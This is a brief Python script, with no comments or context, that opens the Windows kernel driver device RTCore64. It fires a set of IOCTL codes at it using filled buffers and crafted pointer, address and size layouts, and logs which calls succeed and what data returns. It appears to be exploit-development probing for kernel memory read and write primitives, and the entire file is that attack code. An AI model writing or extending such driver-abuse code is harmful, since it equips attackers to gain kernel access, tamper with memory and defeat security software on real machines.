import ctypes, ctypes.wintypes as wt, struct
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.CreateFileW.restype = wt.HANDLE
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
print("dev", h)
outbuf = (ctypes.c_ubyte * 0x1000)()
def run(code, insz, outsz, setup):
    buf = (ctypes.c_ubyte * 0x1000)()
    setup(buf)
    out = wt.DWORD(0)
    ok = k32.DeviceIoControl(h, code, buf, insz, buf, outsz, ctypes.byref(out), None)
    return ok, ctypes.get_last_error(), bytes(buf[:0x80]).hex()
def fill_all(v):
    def f(b):
        for o in range(0, 0x100, 4):
            struct.pack_into("<I", b, o, v)
    return f
def ptr_at(po, ao, so):
    def f(b):
        struct.pack_into("<Q", b, ao, 0x1000)
        struct.pack_into("<I", b, so, 0x40)
        struct.pack_into("<Q", b, po, ctypes.addressof(outbuf))
    return f
for code in (0x80002004, 0x80002040, 0x8000204C, 0x80002048):
    for v in (0x40, 0x1000):
        ok, err, d = run(code, 0x40, 0x1000, fill_all(v))
        print(hex(code), "fill", hex(v), "->", ok, err)
        if ok: print("    ", d)
    for po, ao, so in ((0x10, 0x00, 0x08), (0x18, 0x08, 0x10), (0x20, 0x00, 0x08)):
        ok, err, d = run(code, 0x40, 0x1000, ptr_at(po, ao, so))
        print(hex(code), "ptr@%#x addr@%#x sz@%#x ->" % (po, ao, so), ok, err)
        if ok: print("    ", d)
